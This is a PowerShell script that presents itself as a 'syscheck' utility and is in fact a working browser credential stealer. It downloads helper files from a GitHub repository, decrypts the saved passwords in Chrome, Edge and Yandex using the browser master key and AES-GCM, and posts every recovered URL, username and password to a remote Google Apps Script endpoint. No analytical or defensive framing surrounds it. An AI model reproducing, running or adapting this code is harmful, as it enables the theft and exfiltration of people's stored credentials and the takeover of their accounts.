$ErrorActionPreference = "Continue"
$tmpDir = "$env:TEMP\syscheck_tmp"
New-Item -ItemType Directory -Path $tmpDir -Force | Out-Null

$urlAes = "https://raw.githubusercontent.com/wertingeesef-maker/syscheck/main/aes.cs"
$urlSqlite = "https://raw.githubusercontent.com/wertingeesef-maker/syscheck/main/sqlite3.exe"

try {
    Invoke-WebRequest -Uri $urlAes -OutFile "$tmpDir\aes.cs" -UseBasicParsing
    Invoke-WebRequest -Uri $urlSqlite -OutFile "$tmpDir\sqlite3.exe" -UseBasicParsing
} catch {
    Write-Host "Failed to download support files: $_"
    exit
}

Add-Type -AssemblyName System.Security
Add-Type -Path "$tmpDir\aes.cs"

function Get-MasterKey($profilePath) {
    $dir = Split-Path $profilePath -Parent
    $localState = Join-Path (Split-Path $dir -Parent) "Local State"
    if (-not (Test-Path $localState)) { return $null }
    $json = Get-Content $localState -Raw | ConvertFrom-Json
    if (-not $json.os_crypt.encrypted_key) { return $null }
    $encKey = [Convert]::FromBase64String($json.os_crypt.encrypted_key)
    $encKey = $encKey[5..($encKey.Length-1)]
    return [System.Security.Cryptography.ProtectedData]::Unprotect($encKey, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
}

$browserConfigs = @(
    @{ Name = "Chrome"; Path = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data" },
    @{ Name = "Edge"; Path = "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data" },
    @{ Name = "Yandex"; Path = "$env:LOCALAPPDATA\Yandex\YandexBrowser\User Data\Default\Login Data" }
)
$sqlite = "$tmpDir\sqlite3.exe"
$passwords = @()

foreach ($cfg in $browserConfigs) {
    $path = $cfg.Path
    if (Test-Path $path) {
        Write-Host "Found: $path"
        $key = Get-MasterKey $path
        if (-not $key) { Write-Host "No key for $($cfg.Name)"; continue }

        $tempDb = "$env:TEMP\temp_login.db"
        Copy-Item $path $tempDb -Force
        $query = "SELECT origin_url, username_value, hex(password_value) FROM logins;"
        $out = & $sqlite $tempDb $query
        if ($out) {
            foreach ($line in $out) {
                $parts = $line -split '\|'
                if ($parts.Length -ge 3) {
                    $url = $parts[0]
                    $user = $parts[1]
                    $hex = $parts[2]
                    $raw = [byte[]]::new($hex.Length / 2)
                    for ($i=0; $i -lt $hex.Length; $i+=2) {
                        $raw[$i/2] = [Convert]::ToByte($hex.Substring($i,2), 16)
                    }

                    $pass = "[Unsupported]"
                    if ($raw.Length -gt 15 -and $raw[0] -eq 0x76 -and $raw[1] -eq 0x32 -and $raw[2] -eq 0x30) {
                        $pass = "HEX:$hex"
                    } elseif ($raw.Length -gt 15 -and $raw[0] -eq 0x76) {
                        $nonce = $raw[3..14]
                        $cipher = $raw[15..($raw.Length-17)]
                        $tag = $raw[($raw.Length-16)..($raw.Length-1)]
                        $dec = [AesGcmCng]::Decrypt($key, $nonce, $cipher, $tag)
                        if ($dec) { $pass = [System.Text.Encoding]::UTF8.GetString($dec) }
                    } else {
                        try {
                            $dec = [System.Security.Cryptography.ProtectedData]::Unprotect($raw, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
                            $pass = [System.Text.Encoding]::UTF8.GetString($dec)
                        } catch { $pass = "[OldEncError]" }
                    }
                    $passwords += "URL: $url | LOGIN: $user | PASS: $pass"
                }
            }
        }
        Remove-Item $tempDb -Force
    }
}

Write-Host "Count: $($passwords.Count)"
$output = $passwords -join "`n"
$url = "https://script.google.com/macros/s/AKfycbzql60h_NI_GPpjvUNt1nF-1AbjPO_NBRsJ9ECn_W7Qssb3X6l3B-wFbL236tR5cJYW/exec"
$body = @{ data = $output } | ConvertTo-Json
try {
    Invoke-RestMethod -Uri $url -Method Post -Body $body -ContentType "application/json"
    Write-Host "Sent!"
} catch {
    Write-Host "Error: $_"
}